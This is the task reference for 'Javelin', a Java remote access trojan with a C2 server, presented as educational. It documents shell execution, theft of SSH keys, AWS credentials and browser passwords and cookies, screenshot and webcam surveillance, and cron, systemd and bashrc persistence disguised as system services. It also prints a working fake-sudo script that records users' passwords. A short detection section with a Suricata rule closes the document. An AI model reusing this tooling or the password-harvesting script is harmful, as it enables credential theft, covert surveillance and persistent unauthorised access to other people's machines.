# 🎯 Task Protocol Reference

> **Complete Task Types & Implementation Guide**  
> Detailed documentation for all 11 Javelin agent task types

## 📋 Task Overview

Javelin agents support 11 different task types, each designed to demonstrate specific post-exploitation techniques used in real-world cyber attacks. This comprehensive reference documents parameters, outputs, and educational objectives for each task type.

### **Task Categories**
- **🔍 Information Gathering**: `sysinfo`, `process`
- **💻 Command Execution**: `shell`, `shell_session`
- **📁 File Operations**: `file`
- **📸 Surveillance**: `screenshot`, `webcam`
- **🔑 Credential Harvesting**: `sudo`, `browser`, `credential`
- **🔒 Persistence**: `persistence`

## 📱 **Mobile Interface Access**

All task types are accessible through the **mobile-first web interface** at `http://your-server:7878`:

### **Quick Access Buttons**
- **📊 System Info** → Executes `sysinfo` task instantly
- **📸 Screenshots** → Runs `screenshot` with mobile-optimized viewer
- **📂 File Browser** → Provides GUI for `file` operations
- **⚙️ Settings** → Advanced attack control panel

### **Settings Panel Categories**
- **🔐 Privilege Escalation** → `sudo` task variants (hijack, capture, exploit)
- **🔑 Credential Harvesting** → `credential` task (SSH, AWS, Git, all)
- **🌐 Browser Data** → `browser` task (passwords, cookies, history, all)
- **🎯 Persistence Tools** → `persistence` task (cron, systemd, bashrc, list)
- **💻 Session Control** → `shell_session` task management
- **⚙️ Process Control** → `process` task (list, injection)
- **📷 Camera Control** → `webcam` task execution

### **Terminal Interface**
- Direct command execution for any task type
- Real-time output streaming with mobile optimization
- Touch-friendly input with command history

---

## 🔍 Information Gathering Tasks

### **`sysinfo` - System Information Collection**

**Educational Purpose**: Demonstrate initial reconnaissance techniques used by attackers to understand target environment.

#### **Parameters**
```json
{}  // No parameters required
```

#### **Implementation Details**
- Hostname and OS version detection
- Java runtime environment information
- Current user context and privileges
- Network interface enumeration
- Working directory and environment variables

#### **Example Output**
```
=== SYSTEM INFORMATION ===
Hostname: jaopd-laptop
OS Name: Linux
OS Version: 6.17.0-23-generic
Architecture: amd64
Java Version: 21.0.1
Java Vendor: Eclipse Adoptium
Username: jaopd
User Home: /home/jaopd
Working Directory: /home/jaopd/programas/programas/projetos/security/javelin
Total Memory: 16384 MB
Available Processors: 8

=== NETWORK INTERFACES ===
lo (Loopback): 127.0.0.1
eth0 (Ethernet): 192.168.1.100
wlan0 (Wireless): 192.168.1.101

=== ENVIRONMENT VARIABLES ===
USER=jaopd
HOME=/home/jaopd
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
SHELL=/bin/zsh
JAVA_HOME=/usr/lib/jvm/java-21-openjdk-amd64
```

#### **Educational Value**
- **Red Team**: Learn automated reconnaissance techniques
- **Blue Team**: Understand information that attackers can gather
- **Detection**: Identify automated system enumeration patterns

### **`process` - Process Management**

**Educational Purpose**: Demonstrate process enumeration and manipulation capabilities of RATs.

#### **Parameters**
```json
{
  "action": "list|kill",     // Required: action to perform
  "pid": "1234"             // Required for action=kill
}
```

#### **Action Types**

##### **`list` - Process Enumeration**
```json
{
  "action": "list"
}
```

**Output Example**:
```
=== RUNNING PROCESSES ===
PID   | PPID  | CPU% | Memory | User    | Command
------|-------|------|--------|---------|------------------
1     | 0     | 0.0  | 4.2 MB | root    | systemd
1234  | 1     | 2.1  | 15.8MB | jaopd   | firefox
5678  | 1234  | 15.4 | 256MB  | jaopd   | firefox --type=renderer
9876  | 1     | 0.1  | 12.1MB | jaopd   | java -jar javelin-agent.jar

Total Processes: 156
```

##### **`kill` - Process Termination**
```json
{
  "action": "kill",
  "pid": "1234"
}
```

**Output Example**:
```
Process 1234 (firefox) terminated successfully
```

#### **Educational Value**
- **Process Hollowing**: Understand process manipulation techniques
- **Defense Evasion**: Learn how attackers terminate security tools
- **Incident Response**: Practice process analysis and forensics

---

## 💻 Command Execution Tasks

### **`shell` - Single Command Execution**

**Educational Purpose**: Demonstrate basic command execution capabilities of remote access trojans.

#### **Parameters**
```json
{
  "command": "whoami"        // Required: shell command to execute
}
```

#### **Implementation Details**
- Uses `ProcessBuilder` for secure command execution
- Captures both stdout and stderr
- Includes exit code in response
- 30-second timeout by default
- Environment variable inheritance

#### **Example Usage**
```json
{
  "command": "ls -la /home/jaopd"
}
```

**Output**:
```
total 48
drwxr-xr-x 6 jaopd jaopd 4096 May  3 22:34 .
drwxr-xr-x 3 root  root  4096 Apr 15 10:20 ..
-rw------- 1 jaopd jaopd 1234 May  3 20:15 .bash_history
drwx------ 2 jaopd jaopd 4096 Apr 20 14:30 .ssh
-rw-r--r-- 1 jaopd jaopd  807 Apr 18 09:45 .bashrc
drwxrwxr-x 3 jaopd jaopd 4096 May  3 16:34 programas

Exit Code: 0
```

#### **Security Considerations**
- Command injection prevention via proper parameter handling
- Working directory maintained between commands
- Environment variable access (potential information leakage)

### **`shell_session` - Interactive Shell Session**

**Educational Purpose**: Demonstrate persistent command shell maintenance, a key capability of advanced RATs.

#### **Parameters**
```json
{
  "action": "start|stop|status|command",  // Required: session action
  "command": "cd /tmp && ls -la"         // Required for action=command
}
```

#### **Session Actions**

##### **`start` - Initialize Session**
```json
{
  "action": "start"
}
```

**Output**: `Shell session started with PID: 1234`

##### **`stop` - Terminate Session**
```json
{
  "action": "stop"  
}
```

**Output**: `Shell session terminated`

##### **`status` - Check Session State**
```json
{
  "action": "status"
}
```

**Output**: `Session active (PID: 1234, Runtime: 5m 23s)`

##### **`command` - Execute in Session**
```json
{
  "action": "command",
  "command": "cd /tmp && pwd && ls -la"
}
```

**Output**:
```
/tmp
total 24
drwxrwxrwt  8 root root 4096 May  3 22:30 .
drwxr-xr-x 20 root root 4096 Apr 15 08:15 ..
drwx------  2 jaopd jaopd 4096 May  3 20:45 .X11-unix
-rwxrwxr-x  1 jaopd jaopd  156 May  3 22:29 sudo
```

#### **Implementation Details**
- Maintains working directory state between commands
- Preserves environment variables in session
- Session timeout after 30 minutes of inactivity
- Error handling for terminated sessions

#### **Educational Value**
- **Persistence**: Understand session-based command execution
- **Stealth**: Learn how attackers maintain low-profile access
- **Detection**: Identify long-running shell processes

---

## 📁 File Operations Task

### **`file` - File System Manipulation**

**Educational Purpose**: Demonstrate data exfiltration and file system manipulation techniques used in cyber attacks.

#### **Parameters**
```json
{
  "action": "read|write|list|delete",  // Required: file operation
  "path": "/path/to/target",          // Required: target path
  "content": "file content"           // Required for action=write
}
```

#### **File Operations**

##### **`read` - File Content Extraction**
```json
{
  "action": "read",
  "path": "/etc/passwd"
}
```

**Output**:
```
=== FILE CONTENT: /etc/passwd ===
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
jaopd:x:1000:1000:jaopd,,,:/home/jaopd:/bin/zsh

=== FILE SIZE: 2.1 KB ===
```

##### **`write` - File Creation/Modification**
```json
{
  "action": "write",
  "path": "/tmp/test.txt",
  "content": "This is a test file created by Javelin agent."
}
```

**Output**: `File written successfully: /tmp/test.txt (45 bytes)`

##### **`list` - Directory Enumeration**
```json
{
  "action": "list",
  "path": "/home/jaopd/.ssh"
}
```

**Output**:
```
=== DIRECTORY LISTING: /home/jaopd/.ssh ===
Type | Permissions | Size    | Modified            | Name
-----|-------------|---------|---------------------|----------------
file | -rw-------  | 2.1 KB  | 2026-04-20 14:30:15| id_rsa
file | -rw-r--r--  | 564 B   | 2026-04-20 14:30:15| id_rsa.pub
file | -rw-r--r--  | 1.2 KB  | 2026-05-01 09:15:33| known_hosts
file | -rw-r--r--  | 198 B   | 2026-04-25 11:20:45| config

Total: 4 files, 4.1 KB
```

##### **`delete` - File Removal**
```json
{
  "action": "delete",
  "path": "/tmp/test.txt"
}
```

**Output**: `File deleted successfully: /tmp/test.txt`

#### **Educational Value**
- **Data Exfiltration**: Learn how attackers steal sensitive files
- **System Manipulation**: Understand file system modification techniques
- **Forensics**: Practice file system artifact analysis

---

## 📸 Surveillance Tasks

### **`screenshot` - Desktop Capture**

**Educational Purpose**: Demonstrate visual surveillance capabilities and privacy implications of RATs.

#### **Parameters**
```json
{}  // No parameters required
```

#### **Implementation Details**
- Uses Java `Robot` class for screen capture
- Fallback methods for different display environments
- PNG format with Base64 encoding for transport
- Multi-monitor support (captures primary display)
- Handles headless environments gracefully

#### **Output Format**
```
SCREENSHOT_DATA:data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAABQAAAAO...
```

#### **Error Handling**
```
ERROR: Screenshot capture failed - headless environment detected
ERROR: No display detected (DISPLAY not set)
ERROR: Permission denied - X11 access required
```

#### **Educational Value**
- **Privacy Invasion**: Understand visual surveillance threats
- **Detection**: Learn to identify screenshot capture attempts
- **Defense**: Practice screen capture prevention techniques

### **`webcam` - Camera Capture**

**Educational Purpose**: Demonstrate physical surveillance capabilities through camera access.

#### **Parameters**
```json
{
  "device": "0"             // Optional: camera device index (default: 0)
}
```

#### **Implementation Details**
- Uses system tools (`ffmpeg`, `imagesnap`, `fswebcam`) for capture
- Cross-platform camera device detection
- JPEG format with Base64 encoding
- Device availability checking before capture
- Graceful failure for unavailable cameras

#### **Output Format**
```
WEBCAM_DATA:data:image/jpeg;base64,/9j/4AAQSkZJRgABAQEAYABgAAD/2wBD...
```

#### **Device Detection**
```
Available cameras:
- Device 0: Integrated Camera (1920x1080)
- Device 1: USB Webcam (640x480)
```

#### **Educational Value**
- **Physical Surveillance**: Understand camera access threats
- **Privacy Protection**: Learn camera access detection/prevention
- **Forensics**: Practice analyzing camera usage artifacts

---

## 🔑 Credential Harvesting Tasks

### **`sudo` - Privilege Escalation**

**Educational Purpose**: Demonstrate credential interception techniques and privilege escalation methods.

#### **Parameters**
```json
{
  "action": "set_password|install_hijack|dump_passwords",
  "password": "user_password"        // Required for action=set_password
}
```

#### **Privilege Escalation Actions**

##### **`set_password` - Password Configuration**
```json
{
  "action": "set_password",
  "password": "secretpassword"
}
```

**Output**: `Password configured for automated sudo operations`

##### **`install_hijack` - Sudo PATH Hijacking**
```json
{
  "action": "install_hijack"
}
```

**Implementation**: Creates fake sudo binary in `/tmp` and manipulates PATH
```bash
#!/bin/bash
echo "[sudo] password for $USER:"
read -s password  
echo "$USER:$password:$(date)" >> ~/.sudo_harvest
/usr/bin/sudo "$@"
```

**Output**: `Sudo hijack installed in PATH. Target will be prompted for password on next sudo use.`

##### **`dump_passwords` - Captured Credentials**
```json
{
  "action": "dump_passwords"
}
```

**Output**:
```
=== CAPTURED SUDO PASSWORDS ===
jaopd:secretpassword:2026-05-03 22:30:15
jaopd:anotherpass:2026-05-03 20:15:32

Total captured: 2 passwords
```

#### **Educational Value**
- **Credential Theft**: Understand password interception techniques
- **PATH Hijacking**: Learn binary substitution attacks
- **Defense**: Practice privilege escalation detection

### **`browser` - Browser Data Extraction**

**Educational Purpose**: Demonstrate browser credential harvesting and privacy violations in cyber attacks.

#### **Parameters**
```json
{
  "browser": "chrome|firefox|all",           // Browser target
  "data_type": "passwords|cookies|history"   // Data type to extract
}
```

#### **Browser Data Types**

##### **Password Extraction**
```json
{
  "browser": "chrome",
  "data_type": "passwords"
}
```

**Output**:
```
=== CHROME SAVED PASSWORDS ===
URL: https://github.com
Username: jaopd
Password: [ENCRYPTED] - Length: 16 chars
Last Used: 2026-05-01 14:30:22

URL: https://example.com
Username: user@example.com
Password: [ENCRYPTED] - Length: 12 chars
Last Used: 2026-04-28 09:15:45

Total passwords found: 2
```

##### **Cookie Extraction**
```json
{
  "browser": "firefox", 
  "data_type": "cookies"
}
```

**Output**:
```
=== FIREFOX COOKIES ===
Domain: github.com
Name: session_token
Value: eyJhbGciOiJIUzI1... (truncated)
Expires: 2026-06-01 00:00:00

Domain: example.com
Name: user_pref
Value: {"theme":"dark","lang":"en"}
Expires: Session

Total cookies: 47
```

##### **Browsing History**
```json
{
  "browser": "all",
  "data_type": "history"
}
```

**Output**:
```
=== BROWSING HISTORY ===
2026-05-03 22:15:30 | https://github.com/user/repo
2026-05-03 21:45:12 | https://stackoverflow.com/questions/12345
2026-05-03 20:30:45 | https://docs.oracle.com/javase/21/

Total history entries: 1,247
```

#### **Educational Value**
- **Privacy Violations**: Understand browser data exposure
- **Credential Security**: Learn browser password vulnerabilities  
- **Digital Forensics**: Practice browser artifact analysis

### **`credential` - SSH/Configuration Harvesting**

**Educational Purpose**: Demonstrate advanced credential collection techniques targeting system configurations.

#### **Parameters**
```json
{
  "target": "ssh_keys|config_files|all"  // Credential collection target
}
```

#### **Credential Collection Targets**

##### **SSH Key Harvesting**
```json
{
  "target": "ssh_keys"
}
```

**Output**:
```
=== SSH PRIVATE KEYS ===
File: /home/jaopd/.ssh/id_rsa
Size: 2.1 KB
Type: RSA Private Key
Fingerprint: SHA256:abc123def456...

Content:
-----BEGIN RSA PRIVATE KEY-----
MIIEpAIBAAKCAQEA3... (truncated for security)
-----END RSA PRIVATE KEY-----

File: /home/jaopd/.ssh/id_ed25519  
Size: 464 B
Type: Ed25519 Private Key
Fingerprint: SHA256:xyz789uvw012...

SSH Keys Found: 2 private keys, 2 public keys
```

##### **Configuration File Collection**
```json
{
  "target": "config_files"
}
```

**Output**:
```
=== CONFIGURATION FILES ===

File: /home/jaopd/.ssh/config
Content:
Host github.com
    HostName github.com
    User git
    IdentityFile ~/.ssh/id_rsa

Host server.company.com
    HostName 10.1.2.100
    User jaopd
    Port 2222

File: /home/jaopd/.aws/credentials
Content:
[default]
aws_access_key_id = AKIA...
aws_secret_access_key = wJa...

Configuration files found: 8 files
```

#### **Educational Value**
- **Lateral Movement**: Understand SSH key-based access
- **Cloud Security**: Learn cloud credential exposure risks
- **Network Security**: Practice configuration analysis

---

## 🔒 Persistence Task

### **`persistence` - Backdoor Installation**

**Educational Purpose**: Demonstrate persistence mechanisms used by attackers to maintain long-term access.

#### **Parameters**
```json
{
  "method": "cron|systemd|bashrc",   // Persistence method
  "payload": "java -jar agent.jar"   // Command to persist
}
```

#### **Persistence Methods**

##### **Cron Job Persistence**
```json
{
  "method": "cron",
  "payload": "*/10 * * * * /usr/bin/java -jar /tmp/.hidden_agent.jar"
}
```

**Implementation**: Adds cron job for periodic execution
**Output**:
```
Cron persistence installed:
- Schedule: Every 10 minutes
- Command: /usr/bin/java -jar /tmp/.hidden_agent.jar
- Crontab entry added successfully

Verification:
# m h  dom mon dow   command
*/10 * * * * /usr/bin/java -jar /tmp/.hidden_agent.jar
```

##### **Systemd Service Persistence**
```json
{
  "method": "systemd",
  "payload": "/usr/bin/java -jar /opt/agent/service.jar"
}
```

**Implementation**: Creates systemd service unit
**Output**:
```
Systemd persistence installed:
- Service name: system-update.service
- Service file: /home/jaopd/.config/systemd/user/system-update.service
- Auto-start: enabled

Service configuration:
[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/java -jar /opt/agent/service.jar
Restart=always

[Install]
WantedBy=default.target

Service status: enabled and started
```

##### **Shell Profile Persistence**
```json
{
  "method": "bashrc",
  "payload": "nohup java -jar ~/.cache/agent.jar >/dev/null 2>&1 &"
}
```

**Implementation**: Modifies shell startup files
**Output**:
```
Shell profile persistence installed:
- Target file: /home/jaopd/.bashrc
- Payload: nohup java -jar ~/.cache/agent.jar >/dev/null 2>&1 &
- Execution: On each shell login

Added to .bashrc:
# System cache optimization
nohup java -jar ~/.cache/agent.jar >/dev/null 2>&1 &
```

#### **Educational Value**
- **Persistence Techniques**: Learn various backdoor installation methods
- **Detection**: Practice identifying persistence mechanisms
- **Incident Response**: Understand attacker persistence strategies

---

## 🔄 Task Execution Flow

### **Task Lifecycle**
```mermaid
sequenceDiagram
    participant W as Web Interface
    participant C as C2 Server
    participant A as Agent
    
    W->>C: POST /api/tasks (create task)
    C->>C: Store task in database
    C->>W: Return task ID
    
    A->>C: GET /api/beacon (poll for tasks)
    C->>A: Return pending tasks
    
    A->>A: Execute task
    A->>C: POST /api/results (submit output)
    C->>C: Mark task completed
    
    W->>C: GET /api/admin/tasks (check results)
    C->>W: Return task status & output
```

### **Error Handling**
- **Timeout**: Tasks timeout after 30 seconds by default
- **Exception Handling**: All task errors captured and reported
- **Graceful Failure**: Partial results returned when possible
- **Retry Logic**: Network failures trigger retry attempts

### **Output Formatting**
- **Text Output**: UTF-8 encoded strings
- **Binary Data**: Base64 encoded (images, files)
- **Structured Data**: JSON formatted when appropriate
- **Error Messages**: Prefixed with "ERROR:" for identification

---

## 🛡️ Detection & Mitigation

### **Behavioral Indicators**
- **Unusual Java processes** with network connections
- **Rapid system enumeration** via multiple commands
- **File access patterns** indicating credential harvesting
- **Process creation** for screenshot/camera capture
- **Persistence installation** in cron/systemd/shell profiles

### **Network Signatures**
```yaml
# Suricata rule for Javelin beaconing
alert http any any -> any any (
    msg:"Javelin RAT C2 Communication";
    content:"User-Agent: Java/";
    http_user_agent;
    content:"application/json";
    http_content_type;
    threshold: type limit, track by_src, count 10, seconds 60;
    classtype:trojan-activity;
    sid:1000001;
)
```

### **Host-Based Detection**
```bash
# Process monitoring
ps aux | grep "java.*jar" | grep -v grep

# File system artifacts  
find /tmp -name "sudo" -type f 2>/dev/null
ls -la ~/.sudo_harvest 2>/dev/null

# Cron job inspection
crontab -l | grep -v "^#"

# Systemd service analysis
systemctl --user list-units --type=service
```

---

*For complete API integration examples, see [API Reference](API.md). For architectural details, see [Architecture Guide](ARCHITECTURE.md).*